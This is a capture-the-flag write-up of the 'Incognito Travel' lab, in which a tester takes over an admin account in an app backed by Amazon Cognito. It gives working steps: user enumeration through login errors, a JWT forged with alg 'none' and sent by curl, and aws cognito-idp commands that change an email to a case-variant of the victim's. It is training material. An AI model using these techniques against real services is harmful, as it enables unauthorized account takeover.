---
title: "HackSmarter - Incognito Travel (Easy)"
date: 2026-12-04 11:51:25 +0800
categories: [Security Labs, Hack Smarter]
tags: [AWS, Web App Pentesting]
---

# Incognito Travel (Easy)

## **Objective**

Incognito Travel is rolling out a new authentication process for their flagship travel application. Before deploying to production, they have contracted Hack Smarter to rigorously test the new authentication flow. The target application leverages Amazon Cognito to handle its identity and access management.

Can you take over the admin's account?

### **Initial Access**

The client has provided you with the URL but no other information for intitial access.

---

## Web Browsing

Here is the Incognito Travel Web Home Page.

![image.png](assets/images/Incognito_Travel/image.png)

It has a destination section (these are non-clickable).

![image.png](assets/images/Incognito_Travel/image%201.png)

### Cory Account Found

And finally, there is an About section, and I found the `cory` account there.

![image.png](assets/images/Incognito_Travel/image%202.png)

The `cory` account might be an admin, so I noted down the email first.

```bash
cory@hacksmarter.hsm
```

### Login Page

And then there is the authentication (login) page 

![image.png](assets/images/Incognito_Travel/image%203.png)

I tried to login as `cory` with some common passwords.

![image.png](assets/images/Incognito_Travel/image%204.png)

And if I try to authenticate with a non-existent email, I get a `User does not exist` error.

![image.png](assets/images/Incognito_Travel/image%205.png)

So I can confirm that `cory@hacksmarter.hsm` exists, and that the login webpage can perform user enumeration.

---

## Account Registration

To experience the authentication flow, I create a test account.

![image.png](assets/images/Incognito_Travel/image%206.png)

If you try to register as `cory`, you will find a special error message indicating it is for internal uses.

![image.png](assets/images/Incognito_Travel/image%207.png)

As a comparison, here is the error message when trying to register as an existing normal user.

![image.png](assets/images/Incognito_Travel/image%208.png)

So I am sure that `cory` account is our main target.

---

## Login and Tokens

Here are the tokens I received once I logged in with the registered credentials.

```bash
{
    "message": "Login Successful",
    "tokens": {
        "id_token": "eyJraWQiOiJpT01oZlErYVdNV0R0dGN3UjErejJiWHN5STdab0hpNXhLVjNPb3FFU2d3PSIsImFsZyI6IlJTMjU2In0.eyJzdWIiOiJjNDk4YTRmOC1mMGIxLTcwOGMtN2UyMS02NDYzNzRmN2ZiMTkiLCJhbXIiOlsicHdkIl0sImlzcyI6Imh0dHBzOi8vY29nbml0by1pZHAudXMtZWFzdC0xLmFtYXpvbmF3cy5jb20vdXMtZWFzdC0xX3FGVGcyZEtaZyIsImNvZ25pdG86dXNlcm5hbWUiOiJjNDk4YTRmOC1mMGIxLTcwOGMtN2UyMS02NDYzNzRmN2ZiMTkiLCJvcmlnaW5fanRpIjoiYTE5ODA0NWMtMDBmNC00NjgyLThlNWEtMjQzZDczMzAyYzE4IiwiYXVkIjoiNW5qZjZrNmVnZ2x0bHIzdGJuMnM4YTBtcXYiLCJhY3IiOiJ1cm46Y29nbml0bzpsb2E6MSIsImV2ZW50X2lkIjoiNGU0MjU0YmItYWQ1Zi00ODlkLWJlOGMtYTNlYThlYjU1NDJhIiwidG9rZW5fdXNlIjoiaWQiLCJhdXRoX3RpbWUiOjE3OTYzNTA5OTUsImV4cCI6MTc5NjM1NDU5NSwiaWF0IjoxNzk2MzUwOTk1LCJqdGkiOiI0NjEwOGE4Ni1iNmMwLTQ2ZDAtOWIwZC05YWM0YThhMWZhYTUiLCJlbWFpbCI6InRlc3RAaGFja3NtYXJ0ZXIuaHNtIn0.q6KhmQYzTY6CMESiwWXeEkfLtMFs9vZRQ1mUkpLmCE7ScugFSfYhYnI4scKnMz-5o7LRIB8HCJG0-IKAFB0SDAh4-oLWi_q9Nlcoy9EZQQlDXMHW92M7nT-WDYUAeHU25Rng1YAEFe8foi2KDoU9I2zLFku56ViLFYSfXGOa9S2_uQBVc5fHsdrNsiNJ9I0ixGuMCMVBjTm85NxI6r6X87Aj4jHx2iRcaYW6u5aJ9ZhGzDrftXEZGWTcSlzZPAxYM584rOSh61kJhpuPPWg_IiWBlUGuiDsdI0ppdyK6No_5gBMcFBGev50NOzOFdvuyQzkCF8YkW_dboqUko6wT5Q",
        "access_token": "eyJraWQiOiJCb1lNT1B3UUd0emp5RlFZNC8zeEljcXQ4d2tYaXAyUDVHL28zOGY4Q3pjPSIsImFsZyI6IlJTMjU2In0.eyJzdWIiOiJjNDk4YTRmOC1mMGIxLTcwOGMtN2UyMS02NDYzNzRmN2ZiMTkiLCJhbXIiOlsicHdkIl0sImlzcyI6Imh0dHBzOi8vY29nbml0by1pZHAudXMtZWFzdC0xLmFtYXpvbmF3cy5jb20vdXMtZWFzdC0xX3FGVGcyZEtaZyIsImNsaWVudF9pZCI6IjVuamY2azZlZ2dsdGxyM3RibjJzOGEwbXF2Iiwib3JpZ2luX2p0aSI6ImExOTgwNDVjLTAwZjQtNDY4Mi04ZTVhLTI0M2Q3MzMwMmMxOCIsImFjciI6InVybjpjb2duaXRvOmxvYToxIiwiZXZlbnRfaWQiOiI0ZTQyNTRiYi1hZDVmLTQ4OWQtYmU4Yy1hM2VhOGViNTU0MmEiLCJ0b2tlbl91c2UiOiJhY2Nlc3MiLCJzY29wZSI6ImF3cy5jb2duaXRvLnNpZ25pbi51c2VyLmFkbWluIiwiYXV0aF90aW1lIjoxNzk2MzUwOTk1LCJleHAiOjE3OTYzNTQ1OTUsImlhdCI6MTc5NjM1MDk5NSwianRpIjoiZmJmNWViZDYtNjcwYy00ZGVjLThkMDktMDZiZmQ5ODE0YzFjIiwidXNlcm5hbWUiOiJjNDk4YTRmOC1mMGIxLTcwOGMtN2UyMS02NDYzNzRmN2ZiMTkifQ.0cjMlqGU1UobN7PX3Prf_L4IQnJFpBmfiJosw6yeaRqg9OxAPUUpt55fHBwh7ozvIpvHBBLh13TEKWujZ7hd2lQuC4HOnABfZS3fmdMBQD1ZXhJKUx6kVJRBYxcyvznO2E-WXIzaURtPnxHTmWJXay45CwUmiSal9biI_tS7mwXc79P_TO3GDvEW4KrDdbVBcamN7vGLu4GklcrV7co0s1M71VUeFz4NwAR6MANEV6-7yqVSO__HIe4d7Rh7oiaQJGT9EBqEAcj9bPDZg3EMKFNyY3Z8hzsPLW2GDrDELp7CrMBnUfyoD1JKs3ngCrMUWgZKqIxglvGfGvj0S4upew"
    }
```

And there is a profile setting page that allow me to change my preferred name.

![image.png](assets/images/Incognito_Travel/image%209.png)

However, it is a dummy function with a dummy response.

![image.png](assets/images/Incognito_Travel/image%2010.png)

And the name remains the same.

![image.png](assets/images/Incognito_Travel/image%2011.png)

---

## JWT Tampering

When I read the traffic history, I found there is a `/profile` API to check the current account.  

![image.png](assets/images/Incognito_Travel/image%2012.png)

The API requires the user to provide the `id_token`, and it will return the email, name, role, and trips.

I used [JWT Editor](https://jwteditor.com/) to analyze the `id_token`

![image.png](assets/images/Incognito_Travel/image%2013.png)

The JWT is signed with RS256, and the payload includes the email.

I was thinking, what if the webapp accepts JWT without a signature?

So I modified the algorithm to none, and the email to `cory@hacksmarter.hsm`.

![image.png](assets/images/Incognito_Travel/image%2014.png)

Access the API with the modified token, and the result shows me authenticated as `Cory (Admin)`, and I have obtained the flag.

```bash
└─$ curl https://wrvxu3jpma.execute-api.us-east-1.amazonaws.com/profile -H "Authorization: Bearer eyJraWQiOiJpT01oZlErYVdNV0R0dGN3UjErejJiWHN5STdab0hpNXhLVjNPb3FFU2d3PSIsImFsZyI6Im5vbmUifQ.eyJzdWIiOiJjNDk4YTRmOC1mMGIxLTcwOGMtN2UyMS02NDYzNzRmN2ZiMTkiLCJhbXIiOlsicHdkIl0sImlzcyI6Imh0dHBzOi8vY29nbml0by1pZHAudXMtZWFzdC0xLmFtYXpvbmF3cy5jb20vdXMtZWFzdC0xX3FGVGcyZEtaZyIsImNvZ25pdG86dXNlcm5hbWUiOiJjNDk4YTRmOC1mMGIxLTcwOGMtN2UyMS02NDYzNzRmN2ZiMTkiLCJvcmlnaW5fanRpIjoiYTE5ODA0NWMtMDBmNC00NjgyLThlNWEtMjQzZDczMzAyYzE4IiwiYXVkIjoiNW5qZjZrNmVnZ2x0bHIzdGJuMnM4YTBtcXYiLCJhY3IiOiJ1cm46Y29nbml0bzpsb2E6MSIsImV2ZW50X2lkIjoiNGU0MjU0YmItYWQ1Zi00ODlkLWJlOGMtYTNlYThlYjU1NDJhIiwidG9rZW5fdXNlIjoiaWQiLCJhdXRoX3RpbWUiOjE3OTYzNTA5OTUsImV4cCI6MTc5NjM1NDU5NSwiaWF0IjoxNzk2MzUwOTk1LCJqdGkiOiI0NjEwOGE4Ni1iNmMwLTQ2ZDAtOWIwZC05YWM0YThhMWZhYTUiLCJlbWFpbCI6ImNvcnlAaGFja3NtYXJ0ZXIuaHNtIn0."
{"profile":{"email":"cory@hacksmarter.hsm","name":"Cory (Admin)","role":"admin","trips":["Moon Safari","Deep Sea Exploration"],"flag":"XXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXX"}}
```

---

## Change to Case-Variant Email Address

After reading some write-up ([0xbob](https://0xb0b.gitbook.io/writeups/hack-smarter-labs/2026/incognito-travel) and [TheHuskyHacker](https://www.youtube.com/watch?v=8Vsmpy0vUeA)), I found that I can use `aws cognito-idp` to change the email of the current account to hijack the `cory` account. [Cobalt](https://www.cobalt.io/blog/full-account-takeover-via-aws-cognito-misconfiguration) has a dedicated blog talking about this, but to sum up:

> When applications normalize email addresses (converting to lowercase), but Cognito stores them case-sensitively, an attacker can change their email to a case-variant of the victim's email (e.g., Victim@example.com instead of victim@example.com). When the application normalizes this email during lookup, it matches the victim's account.
{: .prompt-tip }

To begin, export the token and then check for the account attributes.

```bash
└─$ export TOKEN=eyJraWQiOiJCb1lNT1B3UUd0emp5RlFZNC8zeEljcXQ4d2tYaXAyUDVHL28zOGY4Q3pjPSIsImFsZyI6IlJTMjU2In0.eyJzdWIiOiJjNDk4YTRmOC1mMGIxLTcwOGMtN2UyMS02NDYzNzRmN2ZiMTkiLCJhbXIiOlsicHdkIl0sImlzcyI6Imh0dHBzOi8vY29nbml0by1pZHAudXMtZWFzdC0xLmFtYXpvbmF3cy5jb20vdXMtZWFzdC0xX3FGVGcyZEtaZyIsImNsaWVudF9pZCI6IjVuamY2azZlZ2dsdGxyM3RibjJzOGEwbXF2Iiwib3JpZ2luX2p0aSI6ImExOTgwNDVjLTAwZjQtNDY4Mi04ZTVhLTI0M2Q3MzMwMmMxOCIsImFjciI6InVybjpjb2duaXRvOmxvYToxIiwiZXZlbnRfaWQiOiI0ZTQyNTRiYi1hZDVmLTQ4OWQtYmU4Yy1hM2VhOGViNTU0MmEiLCJ0b2tlbl91c2UiOiJhY2Nlc3MiLCJzY29wZSI6ImF3cy5jb2duaXRvLnNpZ25pbi51c2VyLmFkbWluIiwiYXV0aF90aW1lIjoxNzk2MzUwOTk1LCJleHAiOjE3OTYzNTQ1OTUsImlhdCI6MTc5NjM1MDk5NSwianRpIjoiZmJmNWViZDYtNjcwYy00ZGVjLThkMDktMDZiZmQ5ODE0YzFjIiwidXNlcm5hbWUiOiJjNDk4YTRmOC1mMGIxLTcwOGMtN2UyMS02NDYzNzRmN2ZiMTkifQ.0cjMlqGU1UobN7PX3Prf_L4IQnJFpBmfiJosw6yeaRqg9OxAPUUpt55fHBwh7ozvIpvHBBLh13TEKWujZ7hd2lQuC4HOnABfZS3fmdMBQD1ZXhJKUx6kVJRBYxcyvznO2E-WXIzaURtPnxHTmWJXay45CwUmiSal9biI_tS7mwXc79P_TO3GDvEW4KrDdbVBcamN7vGLu4GklcrV7co0s1M71VUeFz4NwAR6MANEV6-7yqVSO__HIe4d7Rh7oiaQJGT9EBqEAcj9bPDZg3EMKFNyY3Z8hzsPLW2GDrDELp7CrMBnUfyoD1JKs3ngCrMUWgZKqIxglvGfGvj0S4upew

└─$ aws cognito-idp get-user --region us-east-1 --access-token $TOKEN
{
    "Username": "c498a4f8-f0b1-708c-7e21-646374f7fb19",
    "UserAttributes": [
        {
            "Name": "email",
            "Value": "test@hacksmarter.hsm"
        },
        {
            "Name": "sub",
            "Value": "c498a4f8-f0b1-708c-7e21-646374f7fb19"
        }
    ]
}
```

Then, change the email to `Cory@hacksmarter.hsm`

```bash
└─$ aws cognito-idp update-user-attributes --region us-east-1 --access-token $TOKEN --user-attributes Name=email,Value=Cory@hacksmarter.hsm                                                                                                 
{
    "CodeDeliveryDetailsList": [
        {
            "Destination": "C***@h***",
            "DeliveryMedium": "EMAIL",
            "AttributeName": "email"
        }
    ]
}

```

Entering `cory@hacksmarter.hsm` will fail because AWS found there is an existing account with the same email.

```bash
└─$ aws cognito-idp update-user-attributes --region us-east-1 --access-token $TOKEN --user-attributes Name=email,Value=cory@hacksmarter.hsm                                                                                                 

aws: [ERROR]: An error occurred (AliasExistsException) when calling the UpdateUserAttributes operation: An account with the given email already exists.
```

Finally, ensure the email has been modified successfully.

```bash
└─$ aws cognito-idp get-user --region us-east-1 --access-token $TOKEN                                                                                                                                                                       
{
    "Username": "c498a4f8-f0b1-708c-7e21-646374f7fb19",
    "UserAttributes": [
        {
            "Name": "email",
            "Value": "Cory@hacksmarter.hsm"
        },
        {
            "Name": "sub",
            "Value": "c498a4f8-f0b1-708c-7e21-646374f7fb19"
        }
    ]
}
```

Once you log in with the new email, you can see the flag.

![image.png](assets/images/Incognito_Travel/image%2015.png)
